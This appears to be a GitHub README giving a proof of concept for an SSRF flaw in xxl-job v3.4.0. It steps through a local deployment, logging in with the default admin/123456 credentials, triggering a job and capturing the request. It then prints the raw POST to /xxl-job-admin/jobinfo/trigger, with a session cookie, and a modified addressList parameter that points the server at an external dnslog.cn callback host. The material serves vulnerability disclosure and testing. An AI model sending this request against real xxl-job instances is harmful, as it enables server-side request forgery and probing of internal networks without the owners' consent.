# xxl-job-ssrf-poc
POC for xxl-job SSRF vulnerability
1.Official download installation package (https://github.com/xuxueli/xxl-job/releases/tag/v3.4.0), local Docker deployment:：
<img width="1174" height="990" alt="image" src="https://github.com/user-attachments/assets/6eaf6fce-dc9b-499f-99cc-2db982447fc3" />
2. Conduct the access test using Computer B. The default password is (admin/123456).
<img width="708" height="400" alt="image" src="https://github.com/user-attachments/assets/3c7086bf-0bbb-40f9-bd25-d404f7c6647a" />
3. Select "Task Management" -- "Add"
<img width="722" height="404" alt="image" src="https://github.com/user-attachments/assets/0ae75599-60c8-45f5-b654-1b34bd9551ff" />
After the addition is complete, select the newly added task ID and then start it.
<img width="740" height="402" alt="image" src="https://github.com/user-attachments/assets/69f6b7f7-c964-4235-bb75-8443fe78e663" />
4. yakit captures data packets:
<img width="746" height="412" alt="image" src="https://github.com/user-attachments/assets/7c3eaf96-8988-431e-bb31-64eec0df65a0" />
POST /xxl-job-admin/jobinfo/trigger HTTP/1.1 
Host: 172.20.10.3:8080 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 
Referer:  http://172.20.10.3:8080/xxl-job-admin/jobinfo 
Cookie: xxl_job_login_token=eyJ1c2VySWQiOiIxIiwiZXhwaXJlVGltZSI6MCwic2lnbmF0dXJlIjoiMzFiZmRkYjcyM2UwNGFmMjkwZjYzMWU3MTMxYTJlNTcifQ 
Origin:  http://172.20.10.3:8080 
Accept-Encoding: gzip, deflate 
X-Requested-With: XMLHttpRequest 
Accept: application/json, text/javascript, */*; q=0.01 
Accept-Language: en-US,en;q=0.9 
Content-Type: application/x-www-form-urlencoded; charset=UTF-8 
Content-Length: 32 
id=5&executorParam=&addressList= 
5. Add the dnslog address after the "addressList" field, and then re-send the packet:
id=5&executorParam=&addressList= http://6vungm.dnslog.cn 
<img width="802" height="264" alt="image" src="https://github.com/user-attachments/assets/737572c6-d783-45bc-92c5-854fba2e2995" />
DNSLOG platform successfully displayed:
<img width="802" height="320" alt="image" src="https://github.com/user-attachments/assets/d8ce4364-94e9-47a2-b4f3-e86993503a17" />
